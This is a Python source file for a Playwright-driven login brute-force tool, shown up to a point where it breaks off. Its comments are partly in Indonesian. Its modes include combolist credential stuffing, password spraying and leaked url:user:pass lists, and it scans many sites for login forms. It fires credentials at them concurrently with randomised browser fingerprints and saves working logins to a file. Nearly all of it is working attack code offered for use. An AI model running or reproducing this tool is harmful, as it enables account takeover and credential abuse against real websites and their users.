import argparse
import sys
import asyncio
import random
import os
import urllib.parse
import time
import signal
import json
from datetime import datetime
from contextlib import suppress

# Auto-detect custom Playwright browsers path (relative to script)
_SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
_CUSTOM_BROWSERS = os.path.join(_SCRIPT_DIR, "venv", "browsers")
if os.path.isdir(_CUSTOM_BROWSERS) and "PLAYWRIGHT_BROWSERS_PATH" not in os.environ:
    os.environ["PLAYWRIGHT_BROWSERS_PATH"] = _CUSTOM_BROWSERS

# Playwright imports with error handling
try:
    from playwright.async_api import async_playwright, TimeoutError as PlaywrightTimeoutError
except ImportError:
    print("[!] Error: playwright not installed. Run: pip install playwright && playwright install chromium")
    sys.exit(1)

# Optional imports with fallbacks
try:
    from fake_useragent import UserAgent
    UA_AVAILABLE = True
except ImportError:
    UA_AVAILABLE = False
    print("[!] Warning: fake-useragent not installed. Using default user agent.")

try:
    from colorama import init, Fore, Style
    init(autoreset=True)
except ImportError:
    class Fore:
        RED = YELLOW = GREEN = CYAN = MAGENTA = WHITE = BLUE = ""
    class Style:
        RESET_ALL = BRIGHT = ""

try:
    from tqdm import tqdm
    TQDM_AVAILABLE = True
except ImportError:
    TQDM_AVAILABLE = False
    print("[!] Warning: tqdm not installed. Progress bar disabled.")

# ============================================================================
# CONFIGURATION
# ============================================================================
MAX_SCAN_THREADS = 10             # Max concurrent URL scanning threads
MAX_CONCURRENT_CONTEXTS = 20      # Max browser contexts per URL during attack
CREDENTIAL_CHUNK_SIZE = 100       # Process credentials in chunks
MAX_RETRIES = 1                   # Retry attempts for failed logins
RETRY_DELAY = 0.5                 # Seconds between retries
REQUEST_DELAY = 0.0001            # Delay between credential attempts (0.1ms)
PAGE_TIMEOUT = 8000               # Page load timeout (ms)
NETWORKIDLE_TIMEOUT = 5000        # Network idle timeout (ms)
LOGIN_CHECK_TIMEOUT = 5000        # Post-login check timeout (ms)
PREFLIGHT_TIMEOUT = 15000         # Pre-flight check timeout (ms)
RESUME_FILE = "resume_v3.cfg"     # Resume state file

# Global flag for graceful shutdown
SHUTDOWN_REQUESTED = False

# Attack mode definitions
MODES = {
    "combolist":   "File username:password (setiap pair dicoba di setiap URL)",
    "sniper":      "File username + file password (semua kombinasi)",
    "single-user": "1 username manual + file password (brute force)",
    "single-pass": "File username + 1 password manual (spray attack)",
    "ulp":         "File url:username:password (tiap line punya URL sendiri)",
}

# Default user agents
DEFAULT_USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
]

# Error page indicators
ERROR_PAGE_INDICATORS = [
    "403 forbidden", "404 not found", "500 internal server error",
    "502 bad gateway", "503 service unavailable", "504 gateway timeout",
    "halaman tidak dapat diakses", "halaman tidak ditemukan",
    "akses ditolak", "tidak dapat mengakses", "terjadi kesalahan",
    "maintenance", "under maintenance", "sedang maintenance",
    "dalam perbaikan", "update terkini", "sistem dalam perbaikan",
    "access denied", "blocked", "you have been blocked",
    "checking your browser", "ddos protection", "please wait while we verify",
    "server error", "service temporarily unavailable",
    "site is temporarily unavailable", "website is offline",
    "this site can't be reached", "connection refused",
]


# ============================================================================
# SIGNAL HANDLERS
# ============================================================================
def signal_handler(signum, frame):
    global SHUTDOWN_REQUESTED
    if SHUTDOWN_REQUESTED:
        # Second Ctrl+C = force quit immediately
        print(Fore.YELLOW + "\n[!] Force quit.")
        os._exit(0)
    SHUTDOWN_REQUESTED = True
    print(Fore.YELLOW + "\n[!] Stopping... (Ctrl+C again to force quit)")


# ============================================================================
# SIMPLE PROGRESS BAR FALLBACK
# ============================================================================
class SimpleProgress:
    def __init__(self, total, desc="Progress", **kwargs):
        self.total = total
        self.current = 0
        self.desc = desc
        self.start_time = time.time()

    def update(self, n=1):
        self.current += n
        elapsed = time.time() - self.start_time
        pct = (self.current / self.total * 100) if self.total > 0 else 0
        print(f"\r{self.desc}: {self.current}/{self.total} ({pct:.1f}%) - {elapsed:.1f}s", end="", flush=True)

    def write(self, msg):
        print(f"\n{msg}")

    def close(self):
        print()


# ============================================================================
# USER AGENT HELPER
# ============================================================================
class UserAgentProvider:
    def __init__(self):
        self.ua = None
        if UA_AVAILABLE:
            try:
                self.ua = UserAgent()
            except Exception as e:
                print(Fore.YELLOW + f"[!] Warning: UserAgent init failed: {e}. Using defaults.")

    @property
    def random(self):
        if self.ua:
            try:
                return self.ua.random
            except:
                pass
        return random.choice(DEFAULT_USER_AGENTS)


# ============================================================================
# UTILITY FUNCTIONS
# ============================================================================
def load_file_lines(filepath):
    try:
        with open(filepath, 'r', encoding='utf-8', errors='ignore') as f:
            lines = [line.strip() for line in f if line.strip()]
            return lines
    except FileNotFoundError:
        print(Fore.RED + f"[!] Error: File not found: {filepath}")
        sys.exit(1)
    except PermissionError:
        print(Fore.RED + f"[!] Error: Permission denied reading: {filepath}")
        sys.exit(1)
    except Exception as e:
        print(Fore.RED + f"[!] Error reading {filepath}: {e}")
        sys.exit(1)


def safe_write_file(filepath, lines):
    try:
        with open(filepath, 'w', encoding='utf-8') as f:
            for line in lines:
                f.write(line + "\n")
        return True
    except Exception as e:
        print(Fore.RED + f"[!] Error writing to {filepath}: {e}")
        return False


def get_random_viewport():
    viewports = [
        {'width': 1920, 'height': 1080},
        {'width': 1366, 'height': 768},
        {'width': 1536, 'height': 864},
        {'width': 1440, 'height': 900},
        {'width': 1280, 'height': 720},
    ]
    return random.choice(viewports)


def extract_sitename(url):
    try:
        parsed_url = urllib.parse.urlparse(url)
        domain_parts = parsed_url.netloc.split('.')
        sitename = domain_parts[0] if domain_parts else "site"
        sitename = "".join(c for c in sitename if c.isalnum() or c in "-_")
        return sitename if sitename else "site"
    except:
        return "site"


def normalize_url(url):
    if not url.startswith(('http://', 'https://')):
        return 'https://' + url
    return url


def chunk_list(lst, chunk_size):
    for i in range(0, len(lst), chunk_size):
        yield lst[i:i + chunk_size]


def format_duration(seconds):
    if seconds < 60:
        return f"{seconds:.1f}s"
    elif seconds < 3600:
        mins = int(seconds // 60)
        secs = int(seconds % 60)
        return f"{mins}m {secs}s"
    else:
        hours = int(seconds // 3600)
        mins = int((seconds % 3600) // 60)
        return f"{hours}h {mins}m"


# ============================================================================
# RESUME STATE
# ============================================================================
def save_resume_state(state):
    try:
        with open(RESUME_FILE, 'w') as f:
            json.dump(state, f, indent=2)
    except Exception as e:
        print(Fore.YELLOW + f"[!] Warning: Could not save resume state: {e}")


def load_resume_state():
    try:
        if os.path.exists(RESUME_FILE):
            with open(RESUME_FILE, 'r') as f:
                return json.load(f)
    except Exception as e:
        print(Fore.YELLOW + f"[!] Warning: Could not load resume state: {e}")
    return None


def clear_resume_state():
    try:
        if os.path.exists(RESUME_FILE):
            os.remove(RESUME_FILE)
    except:
        pass


# ============================================================================
# CREDENTIAL GENERATION BY MODE
# ============================================================================
def generate_credentials(mode, args):
    """Generate credential pairs based on attack mode."""
    if mode == "combolist":
        # Option 1: -u + -p = semua kombinasi
        if args.user_file and args.pass_file:
            users = load_file_lines(args.user_file)
            passwords = load_file_lines(args.pass_file)
            print(Fore.CYAN + f"[*] Combolist: {len(users)} x {len(passwords)} = {len(users) * len(passwords):,} combinations...")
            return [f"{u}:{p}" for u in users for p in passwords]
        # Option 2: -up = file user:pass
        if args.combo_file:
            creds = load_file_lines(args.combo_file)
            valid = [c for c in creds if ":" in c]
            if len(valid) < len(creds):
                print(Fore.YELLOW + f"[!] {len(creds) - len(valid)} invalid entries (no ':' separator)")
            return valid
        print(Fore.RED + "[!] Mode combolist butuh -up (user:pass file) ATAU -u + -p (semua kombinasi)")
        sys.exit(1)

    elif mode == "sniper":
        if not args.user_file or not args.pass_file:
            print(Fore.RED + "[!] Mode sniper butuh file -u (username) dan -p (password)")
            sys.exit(1)
        users = load_file_lines(args.user_file)
        passwords = load_file_lines(args.pass_file)
        print(Fore.CYAN + f"[*] Generating {len(users)} x {len(passwords)} = {len(users) * len(passwords):,} combinations...")
        return [f"{u}:{p}" for u in users for p in passwords]

    elif mode == "single-user":
        if not args.username or not args.pass_file:
            print(Fore.RED + "[!] Mode single-user butuh --username dan -p (password file)")
            sys.exit(1)
        passwords = load_file_lines(args.pass_file)
        return [f"{args.username}:{p}" for p in passwords]

    elif mode == "single-pass":
        if not args.user_file or not args.password:
            print(Fore.RED + "[!] Mode single-pass butuh -u (username file) dan --password")
            sys.exit(1)
        users = load_file_lines(args.user_file)
        return [f"{u}:{args.password}" for u in users]

    elif mode == "ulp":
        # ULP mode returns None — credentials are per-URL, handled in main
        return None

    else:
        print(Fore.RED + f"[!] Unknown mode: {mode}")
        sys.exit(1)


def parse_ulp_file(filepath):
    """Parse ULP file (url:username:password) and group by URL.
    Returns dict: {url: ['user:pass', ...]}
    """
    from collections import defaultdict
    lines = load_file_lines(filepath)
    url_creds = defaultdict(list)
    skipped = 0

    for line in lines:
        line = line.strip().lstrip('\ufeff')  # strip BOM
        if not line:
            continue
        # Split into url:username:password
        # URL might contain : (https://), so we need smart parsing
        # Find the URL part first
        parts = line.split(':')
        if len(parts) < 3:
            skipped += 1
            continue

        # Reconstruct: protocol://host/path : user : pass
        url = None
        username = None
        password = None

        if parts[0] in ('http', 'https'):
            # https://domain.com/path:user:pass
            # parts = ['https', '//domain.com/path', 'user', 'pass']
            # or https://domain.com:user:pass
            # Need to find where URL ends and user:pass begins
            # Strategy: rejoin from end — last part = pass, second-to-last = user, rest = URL
            if len(parts) >= 4:
                password = parts[-1]
                username = parts[-2]
                url = ':'.join(parts[:-2])
            else:
                skipped += 1
                continue
        else:
            # domain.com/path:user:pass OR domain.com:user:pass
            if len(parts) >= 3:
                password = parts[-1]
                username = parts[-2]
                url = ':'.join(parts[:-2])
                # Add https:// if missing
                if not url.startswith(('http://', 'https://')):
                    url = 'https://' + url
            else:
                skipped += 1
                continue

        if url and username and password:
            # Normalize URL: strip jsessionid, trailing slash variations
            clean_url = url.split(';jsessionid=')[0]
            # Remove /index.xhtml suffix for grouping
            base_url = clean_url.rstrip('/')
            for suffix in ['/index.xhtml', '/j_spring_security_check']:
                if base_url.endswith(suffix):
                    base_url = base_url[:-len(suffix)]
                    break
            base_url = base_url.rstrip('/')

            url_creds[base_url].append(f"{username}:{password}")

    if skipped:
        print(Fore.YELLOW + f"[!] Skipped {skipped} invalid lines")

    # Deduplicate credentials per URL
    for url in url_creds:
        url_creds[url] = list(dict.fromkeys(url_creds[url]))

    print(Fore.CYAN + f"[*] ULP: {len(url_creds)} unique URLs, {sum(len(v) for v in url_creds.values())} unique credentials")
    return dict(url_creds)


# ============================================================================
# INTERACTIVE MODE SELECTION
# ============================================================================
def interactive_mode_select():
    """Interactive menu for mode selection."""
    print(Fore.MAGENTA + """
╔══════════════════════════════════════════════════════╗
║          SELECT ATTACK MODE                          ║
╠══════════════════════════════════════════════════════╣
║  [1] Combolist   — user:pass file                    ║
║  [2] Sniper      — user file + pass file (all combo) ║
║  [3] Single User — 1 username + pass file            ║
║  [4] Single Pass — user file + 1 password            ║
╚══════════════════════════════════════════════════════╝
""")
    while True:
        try:
            choice = input(Fore.WHITE + "Pilih mode [1-4]: ").strip()
            mode_map = {"1": "combolist", "2": "sniper", "3": "single-user", "4": "single-pass"}
            if choice in mode_map:
                selected = mode_map[choice]
                print(Fore.GREEN + f"[✓] Mode selected: {selected} — {MODES[selected]}")
                return selected
            print(Fore.RED + "[!] Pilihan tidak valid. Masukkan 1-4.")
        except (EOFError, KeyboardInterrupt):
            print(Fore.YELLOW + "\n[!] Cancelled.")
            sys.exit(0)


# ============================================================================
# PHASE 1: CONCURRENT URL SCANNING (PRE-FLIGHT)
# ============================================================================
async def preflight_check(browser, url, ua):
    """
    Pre-flight check: verify URL is accessible and has a login form.
    Returns: (success: bool, reason: str, extra_info: dict)
    """
    context = None
    try:
        random_ua = ua.random
        random_vp = get_random_viewport()

        context = await browser.new_context(
            user_agent=random_ua,
            viewport=random_vp,
            ignore_https_errors=True
        )
        page = await context.new_page()

        response_status = None

        def handle_response(response):
            nonlocal response_status
            if response.url == url or response.url.rstrip('/') == url.rstrip('/'):
                response_status = response.status

        page.on("response", handle_response)

        # Navigate
        try:
            response = await page.goto(url, timeout=PREFLIGHT_TIMEOUT, wait_until="domcontentloaded")
            if response:
                response_status = response.status
        except Exception as e:
            error_str = str(e).lower()
            if "net::err_name_not_resolved" in error_str:
                return False, "DNS_ERROR", {"error": "Domain tidak ditemukan"}
            if "net::err_connection_refused" in error_str:
                return False, "CONN_REFUSED", {"error": "Koneksi ditolak"}
            if "net::err_connection_reset" in error_str:
                return False, "CONN_RESET", {"error": "Koneksi terputus"}
            if "net::err_connection_timed_out" in error_str:
                return False, "CONN_TIMEOUT", {"error": "Koneksi timeout"}
            if "net::err_ssl" in error_str:
                return False, "SSL_ERROR", {"error": "SSL/Certificate error"}
            if "timeout" in error_str:
                return False, "TIMEOUT", {"error": "Halaman tidak merespons"}
            return False, "NETWORK_ERROR", {"error": str(e)[:50]}

        # Wait for page
        try:
            await page.wait_for_load_state("networkidle", timeout=10000)
        except:
            pass
        await asyncio.sleep(0.5)

        # Check HTTP status
        if response_status:
            if response_status == 403:
                return False, "HTTP_403", {"error": "403 Forbidden"}
            if response_status == 404:
                return False, "HTTP_404", {"error": "404 Not Found"}
            if response_status >= 500:
                return False, f"HTTP_{response_status}", {"error": f"{response_status} Server Error"}

        # Check page content for errors
        try:
            content = (await page.content()).lower()
            page_title = (await page.title()).lower()
            full_text = content + " " + page_title
            for indicator in ERROR_PAGE_INDICATORS:
                if indicator in full_text:
                    return False, "ERROR_PAGE", {"error": f"Terdeteksi: '{indicator}'"}
        except:
            pass

        # Check for login form fields
        has_username = False
        has_password = False
        has_captcha = False

        user_selectors = [
            "input[placeholder='Username']", "input[name='username']",
            "input[id='username']", "input[type='text']", "input[type='email']"
        ]
        pass_selectors = [
            "input[placeholder='Password']", "input[name='password']",
            "input[id='password']", "input[type='password']"
        ]
        captcha_selectors = [
            "input[name='captcha']", "input[id='captcha']",
            "input[placeholder*='captcha' i]", "input[placeholder*='kode' i]",
            ".captcha", "#captcha", "img[src*='captcha']",
            "iframe[src*='recaptcha']", "iframe[src*='hcaptcha']",
            ".g-recaptcha", ".h-captcha",
        ]

        for selector in user_selectors:
            try:
                if await page.is_visible(selector, timeout=2000):
                    has_username = True
                    break
            except:
                continue

        for selector in pass_selectors:
            try:
                if await page.is_visible(selector, timeout=2000):
                    has_password = True
                    break
            except:
                continue

        for selector in captcha_selectors:
            try:
                el = await page.query_selector(selector)
                if el:
                    has_captcha = True
                    break
            except:
                continue

        if not has_username:
            return False, "NO_LOGIN_FORM", {"error": "Field username tidak ditemukan"}
        if not has_password:
            return False, "NO_LOGIN_FORM", {"error": "Field password tidak ditemukan"}

        result_info = {"status": response_status or "unknown", "captcha": has_captcha}
        return True, "OK", result_info

    except PlaywrightTimeoutError:
        return False, "TIMEOUT", {"error": "Halaman timeout"}
    except Exception as e:
        error_str = str(e)
        if "Target closed" in error_str or "Browser closed" in error_str:
            return False, "BROWSER_CLOSED", {"error": "Browser tertutup"}
        return False, "EXCEPTION", {"error": str(e)[:50]}
    finally:
        if context:
            with suppress(Exception):
                await context.close()


async def scan_urls_concurrent(browser, urls, max_threads, ua):
    """
    PHASE 1: Scan all URLs concurrently to find valid login pages.
    Uses semaphore to limit concurrent scans.
    Returns: (valid_urls, scan_results)
    """
    global SHUTDOWN_REQUESTED

    sem = asyncio.Semaphore(max_threads)
    valid_urls = []
    skipped_urls = []
    captcha_urls = []
    lock = asyncio.Lock()

    total = len(urls)
    scanned = 0
    valid_count = 0

    print(Fore.CYAN + f"\n{'='*70}")
    print(Fore.CYAN + f"  PHASE 1: URL SCANNING ({max_threads} threads)")
    print(Fore.CYAN + f"  Total URLs to scan: {total}")
    print(Fore.CYAN + f"{'='*70}\n")

    if TQDM_AVAILABLE:
        pbar = tqdm(total=total, desc="[SCAN]", unit="url", ncols=100,
                    bar_format="{l_bar}{bar}| {n_fmt}/{total_fmt} [{elapsed}<{remaining}]")
    else:
        pbar = SimpleProgress(total=total, desc="[SCAN]")

    async def scan_one(url):
        nonlocal scanned, valid_count

        if SHUTDOWN_REQUESTED:
            return

        target_url = normalize_url(url)
        sitename = extract_sitename(url)

        async with sem:
            ok, reason, info = await preflight_check(browser, target_url, ua)

        async with lock:
            scanned += 1
            if ok:
                valid_count += 1
                has_captcha = info.get("captcha", False)
                valid_urls.append({"url": target_url, "sitename": sitename, "captcha": has_captcha})
                if has_captcha:
                    captcha_urls.append({"url": target_url, "sitename": sitename})
                    pbar.write(Fore.YELLOW + f"  [⚠] {sitename} — OK (CAPTCHA detected)")
                else:
                    pbar.write(Fore.GREEN + f"  [✓] {sitename} — OK")
            else:
                error_msg = info.get('error', reason)
                skipped_urls.append({"url": target_url, "sitename": sitename, "reason": reason, "error": error_msg})
                pbar.write(Fore.RED + f"  [✗] {sitename} — {reason}: {error_msg}")

        pbar.update(1)

    # Launch all scans concurrently
    tasks = [scan_one(url) for url in urls]
    await asyncio.gather(*tasks, return_exceptions=True)

    pbar.close()

    # Summary
    print(Fore.CYAN + f"\n{'─'*70}")
    print(Fore.CYAN + f"  SCAN COMPLETE")
    print(Fore.GREEN + f"  ✓ Valid URLs (login form found): {len(valid_urls)}")
    if captcha_urls:
        print(Fore.YELLOW + f"  ⚠ URLs with CAPTCHA: {len(captcha_urls)}")
    print(Fore.RED + f"  ✗ Skipped/Failed: {len(skipped_urls)}")
    print(Fore.CYAN + f"{'─'*70}\n")

    if valid_urls:
        print(Fore.GREEN + "  Valid URLs yang akan di-attack:")
        for i, v in enumerate(valid_urls, 1):
            captcha_flag = " [CAPTCHA]" if v["captcha"] else ""
            print(Fore.GREEN + f"    {i:3d}. {v['sitename']}{captcha_flag}")
        print()

    return valid_urls, skipped_urls, captcha_urls


# ============================================================================
# PHASE 2: LOGIN ATTACK LOGIC (console-mode style: navigate once, loop fill/submit)
# ============================================================================

USER_SELECTORS = [
    "input[placeholder='Username']", "input[name='username']",
    "input[id='username']", "input[type='text']:first-of-type", "input[type='email']"
]
PASS_SELECTORS = [
    "input[placeholder='Password']", "input[name='password']",
    "input[id='password']", "input[type='password']"
]
LOGIN_BTN_SELECTORS = [
    "button:has-text('Login')", "button:has-text('Sign In')",
    "button:has-text('Masuk')", "button:has-text('Log In')",
    "input[type='submit']", "button[type='submit']"
]
ERROR_TEXTS = [
    "invalid username or password", "wrong password", "user not found",
    "gagal login", "username atau password salah", "login failed",
    "incorrect password", "authentication failed", "invalid credentials"
]
BLOCKED_INDICATORS = [
    "403 forbidden", "access denied", "akses ditolak",
    "you have been blocked", "blocked", "ip blocked"
]


async def find_selector(page, selectors, timeout=300):
    """Find first visible selector from a list."""
    for sel in selectors:
        try:
            if await page.is_visible(sel, timeout=timeout):
                return sel
        except:
            continue
    return None


async def navigate_to_login(page, url):
    """Navigate to URL and check for blocks. Returns (ok, user_sel, pass_sel, btn_sel, error)."""
    try:
        response = await page.goto(url, timeout=PAGE_TIMEOUT, wait_until="domcontentloaded")
    except Exception as e:
        error_str = str(e).lower()
        if any(x in error_str for x in ["net::err_name_not_resolved", "net::err_connection_refused", "net::err_connection_reset"]):
            return False, None, None, None, "NETWORK_ERROR"
        return False, None, None, None, "TIMEOUT/NET"

    # Check 403
    if response and response.status == 403:
        return False, None, None, None, "FORBIDDEN"
    try:
        content = (await page.content()).lower()
        for indicator in BLOCKED_INDICATORS:
            if indicator in content:
                return False, None, None, None, "FORBIDDEN"
    except:
        pass

    # Detect form fields
    user_sel = await find_selector(page, USER_SELECTORS, timeout=500)
    pass_sel = await find_selector(page, PASS_SELECTORS, timeout=500)
    btn_sel = await find_selector(page, LOGIN_BTN_SELECTORS, timeout=300)

    if not user_sel or not pass_sel:
        return False, None, None, None, "NO_FORM"

    return True, user_sel, pass_sel, btn_sel, None


async def fill_and_submit(page, user_sel, pass_sel, btn_sel, username, password):
    """Fill form and submit. Returns (success, error_msg, form_sel_or_none).
    Third return = updated (user_sel, pass_sel, btn_sel) if form was re-detected after reload, else None."""
    try:
        pre_url = page.url

        # Clear and fill (like console-mode setInputValue)
        await page.fill(user_sel, "")
        await page.fill(user_sel, username)
        await page.fill(pass_sel, "")
        await page.fill(pass_sel, password)

        # Submit
        if btn_sel:
            try:
                await page.click(btn_sel)
            except:
                await page.press(pass_sel, "Enter")
        else:
            await page.press(pass_sel, "Enter")

        # Short wait — just enough to see the response
        await asyncio.sleep(0.15)

        # Quick check: did page navigate?
        try:
            await page.wait_for_load_state("domcontentloaded", timeout=2000)
        except:
            pass

        current_url = page.url
        
        # Read page content once for all checks
        content = ""
        try:
            content = (await page.content()).lower()
        except:
            return False, "EXCEPTION", None

        # Check blocked
        for indicator in BLOCKED_INDICATORS:
            if indicator in content:
                return False, "FORBIDDEN", None

        # Check error messages
        for err in ERROR_TEXTS:
            if err in content:
                # Failed but page might still have form — re-detect for speed
                new_user = await find_selector(page, USER_SELECTORS, timeout=200)
                new_pass = await find_selector(page, PASS_SELECTORS, timeout=200)
                if new_user and new_pass:
                    new_btn = await find_selector(page, LOGIN_BTN_SELECTORS, timeout=200)
                    return False, "FAILED", (new_user, new_pass, new_btn)
                return False, "FAILED", None

        # Check URL for errors
        if "error" in current_url.lower() or "fail" in current_url.lower():
            new_user = await find_selector(page, USER_SELECTORS, timeout=200)
            new_pass = await find_selector(page, PASS_SELECTORS, timeout=200)
            if new_user and new_pass:
                new_btn = await find_selector(page, LOGIN_BTN_SELECTORS, timeout=200)
                return False, "FAILED", (new_user, new_pass, new_btn)
            return False, "FAILED", None

        # Still on same page with form visible = failed
        if current_url.split('#')[0] == pre_url.split('#')[0]:
            form_still = await find_selector(page, USER_SELECTORS, timeout=200)
            if form_still:
                pass_still = await find_selector(page, PASS_SELECTORS, timeout=100)
                btn_still = await find_selector(page, LOGIN_BTN_SELECTORS, timeout=100)
                return False, "FAILED", (form_still, pass_still, btn_still) if pass_still else None

        # URL changed — check if it's a real dashboard or just a redirect back to login
        new_form = await find_selector(page, USER_SELECTORS, timeout=300)
        if new_form:
            # Redirected back to login page (different URL but still has form)
            new_pass = await find_selector(page, PASS_SELECTORS, timeout=100)
            new_btn = await find_selector(page, LOGIN_BTN_SELECTORS, timeout=100)
            return False, "FAILED", (new_form, new_pass, new_btn) if new_pass else None

        # URL changed and form gone = SUCCESS
        return True, None, None

    except PlaywrightTimeoutError:
        return False, "TIMEOUT", None
    except Exception as e:
        error_str = str(e)
        if "Target closed" in error_str or "Browser closed" in error_str:
            return False, "BROWSER_CLOSED", None
        return False, "EXCEPTION", None


async def process_credential_chunk(browser, url, credentials_chunk, ua, pbar, results_lock, stats, url_blocked=None, output_file=None):
    """Process credentials console-mode style: navigate once, loop fill/submit."""
    global SHUTDOWN_REQUESTED

    context = None
    chunk_results = []
    stuck_results = []

    try:
        context = await browser.new_context(
            user_agent=ua.random,
            viewport=get_random_viewport(),
            ignore_https_errors=True
        )
        page = await context.new_page()

        # Navigate once and detect form
        ok, user_sel, pass_sel, btn_sel, nav_error = await navigate_to_login(page, url)

        if not ok:
            # Mark all remaining as skipped
            if nav_error == "FORBIDDEN" and url_blocked and not url_blocked.is_set():
                url_blocked.set()
                pbar.write(Fore.RED + f"  [✗] {extract_sitename(url)} | 403 BLOCKED — skipping")
            for _ in credentials_chunk:
                pbar.update(1)
            return chunk_results

        login_url = page.url
        need_reload = False
        consecutive_errors = 0

        for cred_line in credentials_chunk:
            if SHUTDOWN_REQUESTED:
                break
            if url_blocked and url_blocked.is_set():
                pbar.update(1)
                continue
            if ":" not in cred_line:
                pbar.update(1)
                continue

            username, password = cred_line.split(":", 1)

            # Reload page only if needed (form got lost / error)
            if need_reload:
                # Clear cookies & storage to unstick the session
                try:
                    await context.clear_cookies()
                    await page.evaluate("() => { try { localStorage.clear(); sessionStorage.clear(); } catch(e) {} }")
                except:
                    pass
                try:
                    ok2, user_sel2, pass_sel2, btn_sel2, err2 = await navigate_to_login(page, url)
                    if not ok2:
                        if err2 == "FORBIDDEN" and url_blocked and not url_blocked.is_set():
                            url_blocked.set()
                            pbar.write(Fore.RED + f"  [✗] {extract_sitename(url)} | 403 BLOCKED — skipping")
                        for _ in range(credentials_chunk.index(cred_line), len(credentials_chunk)):
                            pbar.update(1)
                        break
                    user_sel, pass_sel, btn_sel = user_sel2, pass_sel2, btn_sel2
                    need_reload = False
                except:
                    try:
                        await page.close()
                        page = await context.new_page()
                        ok2, user_sel2, pass_sel2, btn_sel2, err2 = await navigate_to_login(page, url)
                        if ok2:
                            user_sel, pass_sel, btn_sel = user_sel2, pass_sel2, btn_sel2
                            need_reload = False
                        else:
                            pbar.update(1)
                            continue
                    except:
                        pbar.update(1)
                        continue

            await asyncio.sleep(REQUEST_DELAY)

            success, error_msg, new_form = await fill_and_submit(page, user_sel, pass_sel, btn_sel, username, password)

            async with results_lock:
                stats['total_attempts'] += 1
                if success:
                    stats['successful'] += 1
                    result_line = f"{url}:{username}:{password}"
                    chunk_results.append(result_line)
                    pbar.write(Fore.GREEN + f"  [+] {extract_sitename(url)} | {username}:{password}")
                    # Write to master file real-time
                    if output_file:
                        try:
                            with open(output_file, 'a') as f:
                                f.write(f"{url}:{username}:{password}\n")
                        except: pass
                    need_reload = True
                    consecutive_errors = 0
                elif error_msg == "FORBIDDEN":
                    stats['failed'] += 1
                    if url_blocked and not url_blocked.is_set():
                        url_blocked.set()
                        pbar.write(Fore.RED + f"  [✗] {extract_sitename(url)} | 403 BLOCKED — skipping")
                    pbar.update(1)
                    break
                elif error_msg in ["BROWSER_CLOSED", "EXCEPTION", "TIMEOUT"]:
                    stats['failed'] += 1
                    stats['network_errors'] = stats.get('network_errors', 0) + 1
                    consecutive_errors += 1
                    stuck_results.append(f"{username}:{password} | {error_msg}")
                    # Write stuck to master file real-time
                    if output_file:
                        try:
                            with open(output_file, 'a') as f:
                                f.write(f"STUCK:{url}:{username}:{password}:{error_msg}\n")
                        except: pass
                    need_reload = True  # will clear cookies on next iteration
                    if consecutive_errors >= 5:
                        pbar.update(1)
                        break
                else:
                    # FAILED — check if form was re-detected inline
                    stats['failed'] += 1
                    consecutive_errors = 0
                    if new_form and new_form[0] and new_form[1]:
                        # Form re-detected after reload — use it directly, no navigate needed
                        user_sel, pass_sel, btn_sel = new_form
                        need_reload = False
                    else:
                        # Form lost — need reload + clear cookies
                        need_reload = True

            pbar.update(1)

    except Exception:
        pass
    finally:
        if context:
            with suppress(Exception):
                await context.close()

    return chunk_results, stuck_results


async def attack_single_url(browser, url_info, credentials, ua, seq_num, total_valid, master_results, master_lock, max_contexts, chunk_size, output_file=None):
    """
    Attack a single URL with all credentials.
    This runs concurrently with other URL attacks.
    """
    global SHUTDOWN_REQUESTED

    if SHUTDOWN_REQUESTED:
        return []

    url = url_info["url"]
    sitename = url_info["sitename"]

    site_results = []
    site_stuck = []
    results_lock = asyncio.Lock()
    stats = {'total_attempts': 0, 'successful': 0, 'failed': 0, 'network_errors': 0}
    url_blocked = asyncio.Event()

    if TQDM_AVAILABLE:
        pbar = tqdm(
            total=len(credentials),
            desc=f"{sitename[:18]:<18}",
            unit="c",
            ncols=90,
            bar_format="{desc} {bar}| {n_fmt}/{total_fmt} {percentage:3.0f}% [{elapsed}<{remaining}]"
        )
    else:
        pbar = SimpleProgress(total=len(credentials), desc=sitename)

    start_time = time.time()

    credential_chunks = list(chunk_list(credentials, chunk_size))
    sem = asyncio.Semaphore(max_contexts)

    async def process_with_semaphore(chunk):
        async with sem:
            return await process_credential_chunk(
                browser, url, chunk, ua, pbar, results_lock, stats, url_blocked, output_file
            )

    tasks = [process_with_semaphore(chunk) for chunk in credential_chunks]
    chunk_results = await asyncio.gather(*tasks, return_exceptions=True)

    for result in chunk_results:
        if isinstance(result, tuple) and len(result) == 2:
            site_results.extend(result[0])
            site_stuck.extend(result[1])
        elif isinstance(result, list):
            site_results.extend(result)

    pbar.close()

    elapsed = time.time() - start_time
    speed = stats['total_attempts'] / elapsed if elapsed > 0 else 0

    # Summary line after progress bar
    parts = []
    if stats['successful'] > 0:
        parts.append(Fore.GREEN + f"{stats['successful']} hit")
    parts.append(f"{stats['total_attempts']} tried")
    if site_stuck:
        parts.append(Fore.YELLOW + f"{len(site_stuck)} stuck")
    parts.append(f"{speed:.0f}/s")
    print(Fore.CYAN + f"  {sitename}: " + Fore.WHITE + " | ".join(parts))

    async with master_lock:
        master_results.extend(site_results)

    return site_results


async def attack_all_urls_concurrent(browser, valid_urls, credentials, ua, max_contexts, chunk_size, max_threads=10, output_file=None, ulp_data=None):
    """
    PHASE 2: Attack valid URLs concurrently, limited by max_threads.
    If ulp_data is provided, each URL uses its own credential list.
    """
    global SHUTDOWN_REQUESTED

    total_valid = len(valid_urls)
    concurrent = min(total_valid, max_threads)

    if ulp_data:
        total_creds = sum(len(ulp_data.get(v['url'], [])) for v in valid_urls)
        print(Fore.MAGENTA + f"\n[ATTACK ULP] {total_valid} URLs ({concurrent} concurrent) | {total_creds:,} total creds")
    else:
        print(Fore.MAGENTA + f"\n[ATTACK] {total_valid} URLs ({concurrent} concurrent) | {len(credentials):,} creds/URL | Total: {total_valid * len(credentials):,}")
    if output_file:
        print(Fore.CYAN + f"[OUTPUT] Real-time → {output_file}\n")
